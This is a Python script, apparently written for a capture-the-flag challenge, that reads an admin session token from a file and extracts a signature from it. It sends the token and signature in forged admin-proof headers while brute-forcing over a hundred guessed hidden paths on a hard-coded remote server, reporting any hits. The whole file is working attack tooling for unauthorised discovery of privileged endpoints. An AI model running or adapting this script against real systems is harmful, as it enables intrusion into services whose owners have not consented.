import time,json,base64,urllib.request,urllib.error
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
claims=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))
SIG=claims["adm_sig"]
HDR={"Cookie":"ct_session="+ADMIN,"X-Adm-Sig":SIG,"X-Admin-Sig":SIG,"X-Room-Proof":SIG,"X-Backoffice-Proof":SIG,"X-Proof":SIG,"X-Backoffice-Admin":"true","X-Backoffice":"true"}
words=["room","rooms","decisions","decision","decision-room","decisions-room","board","boardroom","board-room","warroom","war-room","situation-room","control-room","command-center","backoffice","back-office","admin","flag","secret","hq","executive","executive-room","council","chamber","vault","sanctum","inner-sanctum","the-room","the-room-where-it-happens","where-it-happens","real-decisions","room-of-decisions","war-council","council-chamber","board-of-directors","control-plane","ops-room","incident-room","command-room","crisis-room","case-room","briefing-room","conference-room","meeting-room","engine-room","machine-room","server-room","preview-room","backroom","backstage","room-where-it-happens","room-where-the-real-decisions-happen","the-room-where-the-real-decisions-happen","decision-hall","hall-of-decisions","great-room","main-room","inner-room","innercircle","inner-circle","smoke-filled-room","oval-office","corner-office","c-suite","csuite","board-suite","executive-suite","penthouse","ivory-tower","high-command","high-table","top-table","war-table","map-room","chart-room","wardroom","ready-room","cockpit","the-cockpit","helm","the-helm","wheelhouse","conn","the-conn","conning-tower","behind-closed-doors","closed-door","in-camera","executive-session","private-session","star-chamber","privy-council","caucus","caucus-room","cloakroom","smoking-room","drawing-room","regents-room","the-board","the-bridge","the-tank","the-floor","the-pit","trading-floor","war-room-1","decision-center","situation-center"]
paths=[]
for w in words: paths+=["/"+w,"/api/"+w]
for w in ["room","decisions","backoffice","admin","flag","secret","proof","enter","access","grant","session","me","whoami","status","config","invite","boardroom","warroom","control-room","situation-room","hq","executive","council","chamber","vault","sanctum","console","panel","dashboard"]:
    paths+=["/api/internal/"+w,"/api/backoffice/"+w,"/api/admin/"+w,"/api/v1/"+w]
seen=set(); out=[]
for p in paths:
    if p not in seen: seen.add(p); out.append(p)
print("total",len(out),flush=True)
def get(p):
    req=urllib.request.Request(B+p, headers=HDR)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
hits=0
for p in out:
    st,b=get(p)
    if st!=404 and b"404 Not Found" not in b and st!=-1:
        print("HIT",st,p,len(b),b[:200],flush=True); hits+=1
    time.sleep(0.42)
print("DONE hits",hits)
